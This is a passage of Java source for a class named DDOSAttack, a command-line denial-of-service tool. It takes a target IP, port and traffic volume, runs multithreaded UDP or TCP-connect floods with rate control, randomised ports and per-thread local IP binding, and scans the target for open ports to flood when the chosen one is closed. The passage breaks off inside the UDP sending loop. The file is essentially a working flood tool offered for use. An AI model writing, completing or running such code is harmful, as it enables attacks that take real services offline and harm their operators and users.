import java.io.*;
import java.net.*;
import java.nio.ByteBuffer;
import java.nio.channels.ClosedByInterruptException;
import java.nio.channels.DatagramChannel;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicLong;
import java.util.concurrent.atomic.LongAdder;


class DDOSAttack {

    // ==================== Constants ====================
    static final int IP_HEADER_LEN = 20;
    static final int UDP_HEADER_LEN = 8;
    static final int TCP_HEADER_LEN = 20;
    static final int MIN_PAYLOAD = 64;
    static final int MAX_PAYLOAD = 65000;
    static final int TCP_DEFAULT_PAYLOAD = 64;
    static final int UDP_DEFAULT_PAYLOAD = 1490;
    static final long RATE_LIMITER_MAX_WAIT_MS = 100L;
    static final int TCP_PROBE_TIMEOUT_MS = 1000;
    static final int UDP_PROBE_TIMEOUT_MS = 500;
    static final int SCAN_PORT_TIMEOUT_MS = 300;

    static final int[] QUICK_SCAN_PORTS = {
        80, 443, 22, 8080, 8443, 53, 21, 25, 110, 143,
        993, 995, 3306, 5432, 3389, 5900
    };

    // ==================== Config ====================
    static class Config {
        String targetIP;
        int targetPort;
        double gb;
        int packetSize = -1;
        int numThreads = 4;
        int burstSize = 50;
        double rateLimit = 0.0;
        int duration = 0;
        int srcPortBase = -1;
        boolean randomTargetPort = false;
        boolean bindLocal = false;
        boolean varyPayload = true;
        boolean useTcp = false;
        String logFile = null;
        int maxRetries = 3;
        boolean assumeYes = false;
        boolean noCheck = false;
        boolean strictCheck = false;

        long totalPackets;
        int payloadSize;
        int overhead;
        int totalWireBytes;
    }

    // ==================== Statistics ====================
    static class Stats {
        final LongAdder sent = new LongAdder();
        final LongAdder bytesSent = new LongAdder();
        final LongAdder dropped = new LongAdder();
        final AtomicLong attempts = new AtomicLong(0);

        final LongAdder errBind = new LongAdder();
        final LongAdder errPortUnreach = new LongAdder();
        final LongAdder errIO = new LongAdder();
        final LongAdder errOther = new LongAdder();

        static final int ERR_HISTORY_MAX = 10;
        private final ArrayDeque<String> recentErrors = new ArrayDeque<>();
        private int recentErrorsSize = 0;
        private final Object recentErrorsLock = new Object();

        final ErrorRateLimiter errorLimiter = new ErrorRateLimiter(5);

        boolean reserveAttempt(long limit) {
            while (true) {
                long cur = attempts.get();
                if (cur >= limit) return false;
                if (attempts.compareAndSet(cur, cur + 1)) return true;
            }
        }

        void recordError(String category, String tag, String detail) {
            switch (category) {
                case "bind": errBind.increment(); break;
                case "port_unreach": errPortUnreach.increment(); break;
                case "io": errIO.increment(); break;
                default: errOther.increment(); break;
            }
            if (errorLimiter.allow()) {
                synchronized (recentErrorsLock) {
                    recentErrors.addLast("[" + tag + "] " + category + ": " + detail);
                    recentErrorsSize++;
                    while (recentErrorsSize > ERR_HISTORY_MAX) {
                        recentErrors.pollFirst();
                        recentErrorsSize--;
                    }
                }
            }
        }

        List<String> snapshotErrors() {
            synchronized (recentErrorsLock) {
                return new ArrayList<>(recentErrors);
            }
        }

        long totalErrors() {
            return errBind.longValue() + errPortUnreach.longValue()
                 + errIO.longValue() + errOther.longValue();
        }
    }

    // ==================== Error rate limiter ====================
    static class ErrorRateLimiter {
        final int maxPerSec;
        long windowStart;
        int count;
        long suppressed;

        ErrorRateLimiter(int maxPerSec) {
            this.maxPerSec = maxPerSec;
            this.windowStart = System.currentTimeMillis();
        }

        synchronized boolean allow() {
            long now = System.currentTimeMillis();
            if (now - windowStart > 1000) {
                windowStart = now;
                count = 0;
            }
            if (count < maxPerSec) {
                count++;
                return true;
            }
            suppressed++;
            return false;
        }

        synchronized long suppressed() { return suppressed; }
    }

    // ==================== Global rate limiter ====================
    static class GlobalRateLimiter {
        final double tokensPerSecond;
        final double maxTokens;
        double tokens;
        long lastRefillNs;
        final Object lock = new Object();

        GlobalRateLimiter(double secondsPerBurst, int burstSize) {
            if (secondsPerBurst > 0 && burstSize > 0) {
                double tps = burstSize / secondsPerBurst;
                if (tps < 0.001) {
                    System.err.println("[!] rateLimit too large, tokensPerSecond floored at 0.001");
                    tps = 0.001;
                }
                this.tokensPerSecond = tps;
                this.maxTokens = Math.max(1.0, burstSize * 2.0);
            } else {
                this.tokensPerSecond = 0;
                this.maxTokens = 0;
            }
            this.tokens = maxTokens;
            this.lastRefillNs = System.nanoTime();
        }

        void acquire(int n) throws InterruptedException {
            if (tokensPerSecond <= 0) return;
            if (n <= 0) return;
            while (true) {
                synchronized (lock) {
                    refill();
                    if (tokens >= n) {
                        tokens -= n;
                        return;
                    }
                    double needed = n - tokens;
                    double neededMs = needed / tokensPerSecond * 1000.0;
                    long waitMs;
                    if (neededMs > RATE_LIMITER_MAX_WAIT_MS) {
                        waitMs = RATE_LIMITER_MAX_WAIT_MS;
                    } else if (neededMs < 1.0) {
                        waitMs = 1;
                    } else {
                        waitMs = (long) neededMs;
                    }
                    try {
                        lock.wait(waitMs);
                    } catch (InterruptedException e) {
                        Thread.currentThread().interrupt();
                        throw e;
                    }
                }
            }
        }

        private void refill() {
            long now = System.nanoTime();
            double elapsed = (now - lastRefillNs) / 1e9;
            if (elapsed > 0) {
                tokens = Math.min(maxTokens, tokens + elapsed * tokensPerSecond);
                lastRefillNs = now;
            }
        }
    }

    // ==================== Logger ====================
    static class Logger {
        final PrintWriter fp;
        final Object lock = new Object();

        Logger(String path) {
            PrintWriter w = null;
            if (path != null) {
                try {
                    w = new PrintWriter(new FileWriter(path, true));
                } catch (IOException e) {
                    System.err.println("[!] Cannot open log file: " + e.getMessage());
                }
            }
            this.fp = w;
        }

        void log(String msg) {
            synchronized (lock) {
                System.out.println(msg);
                if (fp != null) { fp.println(msg); fp.flush(); }
            }
        }

        void err(String msg) {
            synchronized (lock) {
                System.err.println(msg);
                if (fp != null) { fp.println(msg); fp.flush(); }
            }
        }

        void close() {
            synchronized (lock) {
                if (fp != null) fp.close();
            }
        }
    }

    // ==================== Probe result ====================
    static class ProbeResult {
        boolean tcpReachable = false;
        boolean tcpRefused = false;      // TCP explicitly refused (not timeout)
        Boolean udpReachable = null;     // true=responded, false=ICMP unreachable, null=timeout
        String tcpDetail = "";
        String udpDetail = "";

        // Trigger scan when:
        //   1. UDP explicitly unreachable (ICMP) -> port definitely closed
        //   2. TCP explicitly refused + UDP timeout -> host online but target port likely closed
        boolean definitelyInvalid() {
            if (Boolean.FALSE.equals(udpReachable)) return true;
            if (tcpRefused && udpReachable == null) return true;
            return false;
        }

        boolean likelyReachable() {
            return tcpReachable || Boolean.TRUE.equals(udpReachable);
        }
    }

    // ==================== Port probe ====================
    static ProbeResult probeTarget(String ip, int port, boolean tcpMode, Logger logger) {
        ProbeResult r = new ProbeResult();

        // ---- TCP probe ----
        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress(ip, port), TCP_PROBE_TIMEOUT_MS);
            r.tcpReachable = true;
            r.tcpDetail = "TCP connect succeeded";
        } catch (SocketTimeoutException e) {
            r.tcpDetail = "TCP timeout (" + TCP_PROBE_TIMEOUT_MS + "ms)";
        } catch (ConnectException e) {
            r.tcpRefused = true;
            r.tcpDetail = "TCP refused: " + (e.getMessage() != null ? e.getMessage() : "connection refused");
        } catch (Exception e) {
            r.tcpDetail = "TCP error: " + e.getClass().getSimpleName()
                    + " (" + e.getMessage() + ")";
        }

        if (tcpMode) {
            // TCP mode: TCP refused = port closed
            if (r.tcpRefused) {
                r.udpReachable = Boolean.FALSE;
                r.udpDetail = "skipped (TCP mode, TCP refused)";
            }
            return r;
        }

        if (r.tcpReachable) {
            r.udpDetail = "skipped (TCP already reachable)";
            return r;
        }

        // ---- UDP probe ----
        try (DatagramSocket ds = new DatagramSocket()) {
            ds.setSoTimeout(UDP_PROBE_TIMEOUT_MS);
            ds.connect(InetAddress.getByName(ip), port);
            ds.send(new DatagramPacket(new byte[1], 1));

            byte[] buf = new byte[1024];
            DatagramPacket resp = new DatagramPacket(buf, buf.length);
            try {
                ds.receive(resp);
                r.udpReachable = Boolean.TRUE;
                r.udpDetail = "UDP got " + resp.getLength() + " bytes back";
            } catch (SocketTimeoutException te) {
                r.udpReachable = null;
                r.udpDetail = "UDP no response (may be open but silent, or filtered)";
            } catch (SocketException se) {
                // Any non-timeout SocketException is treated as ICMP unreachable.
                // Windows often throws SocketException with null message on ICMP.
                r.udpReachable = Boolean.FALSE;
                String m = se.getMessage();
                r.udpDetail = "UDP ICMP unreachable: " + (m != null ? m : "no message (Windows ICMP)");
            }
        } catch (UnknownHostException e) {
            r.udpDetail = "UDP unknown host: " + e.getMessage();
        } catch (SocketException e) {
            r.udpDetail = "UDP socket init failed: " + e.getMessage();
        } catch (IOException e) {
            r.udpDetail = "UDP IOException: " + e.getMessage();
        }

        return r;
    }

    static void printProbeResult(ProbeResult r, Logger logger) {
        logger.log("    TCP: " + (r.tcpReachable ? "OPEN" : (r.tcpRefused ? "refused" : "not reachable"))
                + " (" + r.tcpDetail + ")");
        if (r.udpDetail != null && !r.udpDetail.isEmpty()) {
            String udpState;
            if (Boolean.TRUE.equals(r.udpReachable)) udpState = "OPEN";
            else if (Boolean.FALSE.equals(r.udpReachable)) udpState = "CLOSED (ICMP)";
            else udpState = "UNKNOWN (timeout)";
            logger.log("    UDP: " + udpState + " (" + r.udpDetail + ")");
        }
    }

    // ==================== Port scanning ====================
    static boolean checkTcpPort(String ip, int port) {
        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress(ip, port), SCAN_PORT_TIMEOUT_MS);
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    static int scanPorts(String ip, int[] ports, Logger logger) {
        int total = ports.length;
        long startTime = System.currentTimeMillis();
        boolean verbose = total <= 64;

        for (int i = 0; i < total; i++) {
            if (Thread.currentThread().isInterrupted()) {
                logger.log("[!] Scan interrupted");
                return -1;
            }
            int p = ports[i];

            if (verbose || i % 500 == 0 || i == total - 1) {
                logger.log("[>] Probing port: " + p + " (" + (i + 1) + "/" + total + ")");
            }

            if (checkTcpPort(ip, p)) {
                logger.log("[+] Found open port: " + p);
                return p;
            }
        }
        long elapsed = System.currentTimeMillis() - startTime;
        logger.log("[!] Scan complete, no open ports found (elapsed " + (elapsed / 1000.0) + "s)");
        return -1;
    }

    static int promptAndScan(String ip, Logger logger, BufferedReader reader) {
        while (true) {
            logger.log("");
            logger.log("[?] Choose scan mode:");
            logger.log("[*] 1. Quick scan (common ports)");
            logger.log("[*] 2. Full port scan (1-65535, time-consuming)");
            logger.log("[*] 3. Custom range");

            System.out.print("[?] Enter option (1/2/3): ");
            System.out.flush();
            String line;
            try {
                line = reader.readLine();
            } catch (IOException e) {
                return -1;
            }
            if (line == null) return -1;
            line = line.trim();

            int[] ports = null;
            if ("1".equals(line)) {
                ports = QUICK_SCAN_PORTS;
                logger.log("[>] Scan range: quick scan (" + QUICK_SCAN_PORTS.length + " common ports)");
            } else if ("2".equals(line)) {
                ports = new int[65535];
                for (int i = 0; i < 65535; i++) ports[i] = i + 1;
                logger.log("[>] Scan range: full ports 1-65535 (may take hours)");
            } else if ("3".equals(line)) {
                try {
                    System.out.print("[?] Start port: ");
                    System.out.flush();
                    String s = reader.readLine();
                    if (s == null) return -1;
                    int start = Integer.parseInt(s.trim());

                    System.out.print("[?] End port: ");
                    System.out.flush();
                    String e = reader.readLine();
                    if (e == null) return -1;
                    int end = Integer.parseInt(e.trim());

                    if (start < 1 || end > 65535 || start > end) {
                        logger.log("[!] Invalid port range, please retry");
                        continue;
                    }
                    ports = new int[end - start + 1];
                    for (int i = 0; i < ports.length; i++) ports[i] = start + i;
                    logger.log("[>] Scan range: " + start + "-" + end + " (" + ports.length + " ports)");
                } catch (NumberFormatException ex) {
                    logger.log("[!] Invalid input, please retry");
                    continue;
                } catch (IOException ex) {
                    return -1;
                }
            } else {
                logger.log("[!] Please enter 1, 2, or 3");
                continue;
            }

            logger.log("[>] Scanning ports " + ports[0] + "-" + ports[ports.length - 1] + ", please wait...");
            return scanPorts(ip, ports, logger);
        }
    }

    static int interactiveResolvePort(String ip, int originalPort,
                                       Logger logger, BufferedReader reader) {
        logger.log("[!] Target port " + originalPort + " is likely closed or unreachable.");
        logger.log("    (TCP refused, or UDP ICMP unreachable)");

        while (true) {
            System.out.print("[?] Start port scan to find an available port? (y/n): ");
            System.out.flush();
            String choice;
            try {
                choice = reader.readLine();
            } catch (IOException e) {
                return -1;
            }
            if (choice == null) return -1;
            choice = choice.trim().toLowerCase();

            if ("y".equals(choice) || "yes".equals(choice)) {
                int found = promptAndScan(ip, logger, reader);
                if (found > 0) {
                    logger.log("[+] Will use scan-discovered port: " + found);
                    return found;
                }
                while (true) {
                    System.out.print("[?] Force send using original port " + originalPort + "? (y/n): ");
                    System.out.flush();
                    String force;
                    try {
                        force = reader.readLine();
                    } catch (IOException e) {
                        return -1;
                    }
                    if (force == null) return -1;
                    force = force.trim().toLowerCase();
                    if ("y".equals(force) || "yes".equals(force)) {
                        logger.log("[*] Will force-send using original port " + originalPort);
                        return originalPort;
                    } else if ("n".equals(force) || "no".equals(force)) {
                        logger.log("[>] User cancelled");
                        return -1;
                    } else {
                        logger.log("[!] Please enter y or n");
                    }
                }
            } else if ("n".equals(choice) || "no".equals(choice)) {
                while (true) {
                    System.out.print("[?] Force send using original port " + originalPort + "? (y/n): ");
                    System.out.flush();
                    String force;
                    try {
                        force = reader.readLine();
                    } catch (IOException e) {
                        return -1;
                    }
                    if (force == null) return -1;
                    force = force.trim().toLowerCase();
                    if ("y".equals(force) || "yes".equals(force)) {
                        logger.log("[*] Will force-send using original port " + originalPort);
                        return originalPort;
                    } else if ("n".equals(force) || "no".equals(force)) {
                        logger.log("[>] User cancelled");
                        return -1;
                    } else {
                        logger.log("[!] Please enter y or n");
                    }
                }
            } else {
                logger.log("[!] Please enter y or n");
            }
        }
    }

    // ==================== Main ====================
    public static void main(String[] args) throws Exception {
        Config cfg = new Config();
        if (!parseArgs(args, cfg)) return;

        finalizeConfig(cfg);
        if (cfg.totalPackets <= 0) {
            System.err.println("[!] Traffic too small after finalization");
            System.exit(1);
        }

        Logger logger = new Logger(cfg.logFile);

        List<InetAddress> localAddresses = new ArrayList<>();
        if (cfg.bindLocal) {
            localAddresses = enumerateLocalAddresses();
            if (localAddresses.isEmpty()) {
                logger.err("[!] No usable local addresses, --bind-local disabled");
                cfg.bindLocal = false;
            }
        }

        InetSocketAddress[] portAddresses = null;
        if (cfg.randomTargetPort && !cfg.useTcp) {
            portAddresses = new InetSocketAddress[65536];
            for (int i = 1; i <= 65535; i++) {
                portAddresses[i] = new InetSocketAddress(cfg.targetIP, i);
            }
        }

        Stats stats = new Stats();
        GlobalRateLimiter limiter = new GlobalRateLimiter(cfg.rateLimit, cfg.burstSize);

        printSummary(cfg, logger);

        // ==================== Port probe + scan fallback ====================
        if (cfg.noCheck) {
            logger.log("[*] Port check skipped (--no-check)");
        } else {
            logger.log("[*] Probing target " + cfg.targetIP + ":" + cfg.targetPort + " ...");
            ProbeResult probe = probeTarget(cfg.targetIP, cfg.targetPort, cfg.useTcp, logger);
            printProbeResult(probe, logger);

            if (probe.definitelyInvalid()) {
                if (cfg.strictCheck) {
                    logger.err("[!] --strict-check: target port confirmed unreachable, aborting.");
                    logger.err("    Use --no-check to skip this and force attack.");
                    logger.close();
                    System.exit(1);
                }
                if (System.console() == null) {
                    logger.err("[!] Target port confirmed unreachable and no TTY for interactive scan.");
                    logger.err("    - Add --no-check to skip probe and force attack");
                    logger.err("    - Or add --strict-check to abort on unreachable probe");
                    logger.close();
                    System.exit(1);
                }
                BufferedReader reader = new BufferedReader(new InputStreamReader(System.in));
                int resolved = interactiveResolvePort(
                        cfg.targetIP, cfg.targetPort, logger, reader);
                if (resolved < 0) {
                    logger.close();
                    return;
                }
                cfg.targetPort = resolved;
                logger.log("[+] Final target port: " + cfg.targetPort);
            } else if (!probe.likelyReachable()) {
                logger.log("[!] WARNING: target did not respond to TCP/UDP probe (ICMP may be filtered).");
                logger.log("    Proceeding anyway...");
            } else {
                logger.log("[+] Target reachable.");
            }
        }

        // ==================== Final confirmation ====================
        if (!confirmAttack(cfg, logger)) {
            logger.log("[>] User cancelled");
            logger.close();
            return;
        }

        long startTime = System.currentTimeMillis();
        if (cfg.useTcp) {
            runTcpAttack(cfg, stats, limiter, localAddresses, logger);
        } else {
            runUdpAttack(cfg, stats, limiter, portAddresses, localAddresses, logger);
        }
        long elapsed = System.currentTimeMillis() - startTime;

        printFinalStats(cfg, stats, elapsed, logger);
        logger.close();
    }

    // ==================== Argument parsing ====================
    static final Set<String> NEGATIVE_VALUE_OPTIONS = new HashSet<>(Arrays.asList(
            "-s", "--src-port"
    ));

    static boolean parseArgs(String[] args, Config cfg) {
        Map<String, String> params = new HashMap<>();
        for (int i = 0; i < args.length; i++) {
            String arg = args[i];
            if (!arg.startsWith("-")) {
                System.err.println("[!] Unexpected argument: " + arg);
                return false;
            }
            if (arg.startsWith("--") && arg.contains("=")) {
                int eq = arg.indexOf('=');
                params.put(arg.substring(0, eq), arg.substring(eq + 1));
                continue;
            }
            boolean isLong = arg.startsWith("--");
            boolean takesValue = isLong || NEGATIVE_VALUE_OPTIONS.contains(arg)
                    || isKnownValueOption(arg);
            if (takesValue && i + 1 < args.length && isValue(args[i + 1], arg)) {
                params.put(arg, args[i + 1]);
                i++;
            } else if (isLong) {
                System.err.println("[!] " + arg + " requires a value");
                return false;
            } else {
                params.put(arg, "true");
            }
        }

        if (params.containsKey("-h") || params.containsKey("--help")) {
            printUsage();
            return false;
        }

        cfg.targetIP = params.getOrDefault("-t", params.get("--target"));
        if (cfg.targetIP == null) {
            System.err.println("[!] Missing -t/--target");
            return false;
        }
        try {
            InetAddress.getByName(cfg.targetIP);
        } catch (UnknownHostException e) {
            System.err.println("[!] Invalid target IP: " + cfg.targetIP);
            return false;
        }

        String portStr = params.getOrDefault("-p", params.get("--port"));
        if (portStr == null) {
            System.err.println("[!] Missing -p/--port");
            return false;
        }
        try {
            cfg.targetPort = Integer.parseInt(portStr);
        } catch (NumberFormatException e) {
            System.err.println("[!] Invalid port: " + portStr);
            return false;
        }
        if (cfg.targetPort < 1 || cfg.targetPort > 65535) {
            System.err.println("[!] Port out of range: " + cfg.targetPort);
            return false;
        }

        String gbStr = params.getOrDefault("-g", params.get("--gb"));
        if (gbStr == null) {
            System.err.println("[!] Missing -g/--gb");
            return false;
        }
        try {
            cfg.gb = Double.parseDouble(gbStr);
        } catch (NumberFormatException e) {
            System.err.println("[!] Invalid GB: " + gbStr);
            return false;
        }
        if (cfg.gb <= 0) {
            System.err.println("[!] GB must be > 0");
            return false;
        }

        String threadsStr = params.getOrDefault("-P", params.get("-T"));
        if (threadsStr == null) threadsStr = params.get("--processes");
        if (threadsStr == null) threadsStr = params.get("--threads");
        if (threadsStr != null) {
            try { cfg.numThreads = Integer.parseInt(threadsStr); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid thread count: " + threadsStr);
                return false;
            }
            if (cfg.numThreads < 1) {
                System.err.println("[!] Thread count must be >= 1");
                return false;
            }
        }

        if (params.containsKey("-b") || params.containsKey("--burst")) {
            String s = params.getOrDefault("-b", params.get("--burst"));
            try { cfg.burstSize = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid burst size: " + s);
                return false;
            }
            if (cfg.burstSize < 1) {
                System.err.println("[!] Burst size must be >= 1");
                return false;
            }
        }

        if (params.containsKey("-r") || params.containsKey("--rate")) {
            String s = params.getOrDefault("-r", params.get("--rate"));
            try { cfg.rateLimit = Double.parseDouble(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid rate: " + s);
                return false;
            }
            if (cfg.rateLimit < 0) {
                System.err.println("[!] Rate must be >= 0");
                return false;
            }
        }

        if (params.containsKey("-d") || params.containsKey("--duration")) {
            String s = params.getOrDefault("-d", params.get("--duration"));
            try { cfg.duration = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid duration: " + s);
                return false;
            }
            if (cfg.duration < 0) {
                System.err.println("[!] Duration must be >= 0");
                return false;
            }
        }

        if (params.containsKey("-s") || params.containsKey("--src-port")) {
            String s = params.getOrDefault("-s", params.get("--src-port"));
            try { cfg.srcPortBase = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] Invalid src-port: " + s);
                return false;
            }
            if (cfg.srcPortBase != -1 && (cfg.srcPortBase < 1 || cfg.srcPortBase > 65535)) {
                System.err.println("[!] src-port must be -1 or 1-65535");
                return false;
            }
        }

        boolean sizeUserSpecified = false;
        if (params.containsKey("--size")) {
            String s = params.get("--size");
            try { cfg.packetSize = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] --size must be an integer, got: " + s);
                return false;
            }
            sizeUserSpecified = true;
        }

        cfg.randomTargetPort = params.containsKey("--random-port");
        cfg.bindLocal = params.containsKey("--bind-local");
        cfg.useTcp = params.containsKey("--tcp");
        cfg.varyPayload = !params.containsKey("--no-vary");
        cfg.assumeYes = params.containsKey("-y") || params.containsKey("--yes");
        cfg.noCheck = params.containsKey("--no-check");
        cfg.strictCheck = params.containsKey("--strict-check");

        if (cfg.noCheck && cfg.strictCheck) {
            System.err.println("[!] --no-check and --strict-check are mutually exclusive");
            return false;
        }

        if (params.containsKey("--log")) cfg.logFile = params.get("--log");

        if (params.containsKey("--max-retries")) {
            String s = params.get("--max-retries");
            try { cfg.maxRetries = Integer.parseInt(s); }
            catch (NumberFormatException e) {
                System.err.println("[!] --max-retries must be an integer, got: " + s);
                return false;
            }
            if (cfg.maxRetries < 0) {
                System.err.println("[!] max-retries must be >= 0");
                return false;
            }
        }

        if (cfg.useTcp) {
            if (!sizeUserSpecified) cfg.packetSize = TCP_DEFAULT_PAYLOAD;
            if (cfg.randomTargetPort) {
                System.err.println("[!] --random-port ignored in TCP mode");
                cfg.randomTargetPort = false;
            }
            if (params.containsKey("--no-vary")) {
                System.err.println("[!] --no-vary ignored in TCP mode");
            }
            cfg.varyPayload = false;
        } else {
            if (!sizeUserSpecified) cfg.packetSize = UDP_DEFAULT_PAYLOAD;
        }

        return true;
    }

    static boolean isKnownValueOption(String opt) {
        switch (opt) {
            case "-t": case "-p": case "-g": case "-P": case "-T":
            case "-b": case "-r": case "-d":
                return true;
            default:
                return false;
        }
    }

    static boolean isValue(String s, String prevOpt) {
        if (s == null || s.isEmpty()) return false;
        if (!s.startsWith("-")) return true;
        if (NEGATIVE_VALUE_OPTIONS.contains(prevOpt)) {
            try { Double.parseDouble(s); return true; }
            catch (NumberFormatException e) { return false; }
        }
        return false;
    }

    // ==================== Finalize config ====================
    static void finalizeConfig(Config cfg) {
        if (cfg.packetSize < MIN_PAYLOAD) cfg.packetSize = MIN_PAYLOAD;
        if (cfg.packetSize > MAX_PAYLOAD) cfg.packetSize = MAX_PAYLOAD;

        if (cfg.useTcp) {
            cfg.payloadSize = cfg.packetSize;
            cfg.overhead = IP_HEADER_LEN + TCP_HEADER_LEN;
        } else {
            cfg.payloadSize = cfg.packetSize;
            cfg.overhead = IP_HEADER_LEN + UDP_HEADER_LEN;
        }
        cfg.totalWireBytes = cfg.payloadSize + cfg.overhead;

        long targetBytes = (long)(cfg.gb * 1024.0 * 1024.0 * 1024.0);
        cfg.totalPackets = targetBytes / cfg.totalWireBytes;
        if (cfg.totalPackets <= 0) cfg.totalPackets = 0;
    }

    // ==================== Local address enumeration ====================
    static List<InetAddress> enumerateLocalAddresses() {
        List<InetAddress> result = new ArrayList<>();
        try {
            Enumeration<NetworkInterface> ifaces = NetworkInterface.getNetworkInterfaces();
            if (ifaces == null) return result;
            for (NetworkInterface iface : Collections.list(ifaces)) {
                if (!iface.isUp() || iface.isLoopback()) continue;
                for (InterfaceAddress ia : iface.getInterfaceAddresses()) {
                    InetAddress addr = ia.getAddress();
                    if (addr instanceof Inet4Address) result.add(addr);
                }
            }
        } catch (SocketException e) {
            System.err.println("[!] Failed to enumerate interfaces: " + e.getMessage());
        }
        return result;
    }

    // ==================== Usage ====================
    static void printUsage() {
        System.out.println("[+] Usage: java DDOSAttack -t <IP> -p <PORT> -g <GB> [options]");
        System.out.println();
        System.out.println("[+] Required:");
        System.out.println("  -t, --target        Target IP");
        System.out.println("  -p, --port          Target port");
        System.out.println("  -g, --gb            Total traffic (GB)");
        System.out.println();
        System.out.println("[+] Optional:");
        System.out.println("  -P, --processes     Thread count (default 4)");
        System.out.println("  -T, --threads       Same as -P (alias)");
        System.out.println("  -b, --burst         Packets per burst (default 50)");
        System.out.println("  -r, --rate          Seconds per burst, global rate = burstSize/rate pps");
        System.out.println("  -d, --duration      Duration in seconds (default 0 = until finished)");
        System.out.println("  -s, --src-port      Source port base, -1 = random (default -1)");
        System.out.println("  --size              Payload size (default UDP 1490, TCP 64)");
        System.out.println("  --random-port       Randomize target port (UDP only)");
        System.out.println("  --bind-local        Bind each thread to a different local IP");
        System.out.println("  --tcp               TCP connect flood (not SYN)");
        System.out.println("  --vary / --no-vary  Payload variation (UDP only, default: on)");
        System.out.println("  -y, --yes           Skip interactive confirmation (for scripts / CI)");
        System.out.println("  --no-check          Skip target port connectivity probe");
        System.out.println("  --strict-check      Exit when port confirmed unreachable (no scan/attack)");
        System.out.println("  --log <file>        Log file path");
        System.out.println("  --max-retries       Max retries per packet (default 3)");
        System.out.println("  -h, --help          Show this help");
        System.out.println();
        System.out.println("[+] Notes:");
        System.out.println("  * By default, a connectivity probe is run (TCP 1s + UDP 500ms).");
        System.out.println("  * Scan is triggered when:");
        System.out.println("    - UDP explicitly unreachable (ICMP), OR");
        System.out.println("    - TCP explicitly refused + UDP timeout (host online, port likely closed)");
        System.out.println("  * When triggered:");
        System.out.println("    - Interactive: asks whether to scan ports (quick/full/custom)");
        System.out.println("    - After scan finds a port, target port is switched, then final confirmation");
        System.out.println("    - If scan finds nothing, asks whether to force original port");
        System.out.println("    - With --strict-check, exits immediately");
        System.out.println("    - Without TTY, exits with hint");
        System.out.println("  * Traffic accounting includes headers (UDP +28B, TCP +40B).");
        System.out.println("  * Total attempts are strictly capped via CAS, never exceeds target.");
        System.out.println("  * --yes is required when stdin is not a TTY.");
    }

    // ==================== Summary and confirmation ====================
    static void printSummary(Config cfg, Logger logger) {
        logger.log("");
        logger.log("[+] target=" + cfg.targetIP + ":" + cfg.targetPort
                + "  proto=" + (cfg.useTcp ? "TCP" : "UDP")
                + "  traffic=" + String.format("%.2f", cfg.gb) + "GB"
                + "  packets=" + cfg.totalPackets
                + "  threads=" + cfg.numThreads
                + "  payload=" + cfg.payloadSize + "B"
                + "  wire=" + cfg.totalWireBytes + "B"
                + (cfg.randomTargetPort ? "  random-port" : ""));
        if (cfg.rateLimit > 0) {
            logger.log("[+] Global rate: "
                    + String.format("%.0f", cfg.burstSize / cfg.rateLimit) + " pps");
        }
        if (cfg.bindLocal) {
            logger.log("[+] Per-thread local IP bind (Java cannot spoof source IP)");
        }
        logger.log("[+] Attempts strictly capped at " + cfg.totalPackets);
    }

    static boolean confirmAttack(Config cfg, Logger logger) {
        if (cfg.assumeYes) return true;
        if (System.console() == null) {
            logger.err("[!] No TTY detected, cannot prompt. Add -y/--yes for non-interactive use.");
            return false;
        }
        try {
            System.out.print("\n[!] Confirm attack " + cfg.targetIP + ":" + cfg.targetPort
                    + " (yes/no): ");
            System.out.flush();
            BufferedReader reader = new BufferedReader(new InputStreamReader(System.in));
            String line = reader.readLine();
            return line != null && line.trim().equalsIgnoreCase("yes");
        } catch (IOException e) {
            return false;
        }
    }

    // ==================== UDP attack ====================
    static void runUdpAttack(Config cfg, Stats stats, GlobalRateLimiter limiter,
                              InetSocketAddress[] portAddresses,
                              List<InetAddress> localAddresses, Logger logger) throws Exception {
        ExecutorService executor = Executors.newFixedThreadPool(cfg.numThreads);
        List<Future<?>> futures = new ArrayList<>();
        long perThread = cfg.totalPackets / cfg.numThreads;
        long extra = cfg.totalPackets % cfg.numThreads;

        for (int i = 0; i < cfg.numThreads; i++) {
            long quota = perThread + (i < extra ? 1 : 0);
            final int threadId = i;
            futures.add(executor.submit(() ->
                    udpWorker(threadId, quota, cfg, stats, limiter,
                              portAddresses, localAddresses, logger)));
        }
        logger.log("[+] Attack started, Ctrl+C to stop");
        monitorProgress(cfg, stats, futures, executor, logger);
    }

    static void udpWorker(int threadId, long perThreadQuota, Config cfg, Stats stats,
                          GlobalRateLimiter limiter,
                          InetSocketAddress[] portAddresses,
                          List<InetAddress> localAddresses, Logger logger) {
        String tag = "T" + threadId;
        ThreadLocalRandom rnd = ThreadLocalRandom.current();
        List<byte[]> pool = buildVariantPool(cfg.payloadSize, 512, cfg.varyPayload, rnd);

        InetAddress bindAddr = null;
        int bindPort = 0;
        if (cfg.bindLocal && !localAddresses.isEmpty()) {
            bindAddr = localAddresses.get(threadId % localAddresses.size());
        }
        if (cfg.srcPortBase >= 0) bindPort = cfg.srcPortBase + threadId;

        DatagramChannel channel = null;
        long sent = 0, bytes = 0, dropped = 0;
        long lastReportSent = 0, lastReportBytes = 0, lastReportDropped = 0;
        long packetCounter = 0;
        long localAttempts = 0;
        int consecutiveFail = 0;
        boolean interrupted = false;

        try {
            channel = openUdpChannel(bindAddr, bindPort, tag, stats);
            InetSocketAddress dest = new InetSocketAddress(cfg.targetIP, cfg.targetPort);

            while (!Thread.currentThread().isInterrupted() && localAttempts < perThreadQuota) {
                int toSend = (int) Math.min(cfg.burstSize, perThreadQuota - localAttempts);
                if (toSend <= 0) break;

                try {
                    limiter.acquire(toSend);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }

                for (int j = 0; j < toSend; j++) {
                    if (Thread.currentThread().isInterrupted()) break;
                    if (localAttempts >= perThreadQuota) break;
                    if (!stats.reserveAttempt(cfg.totalPackets)) return;
                    localAttempts++;

                    byte[] payload = pool.get((int)(packetCounter % pool.size()));
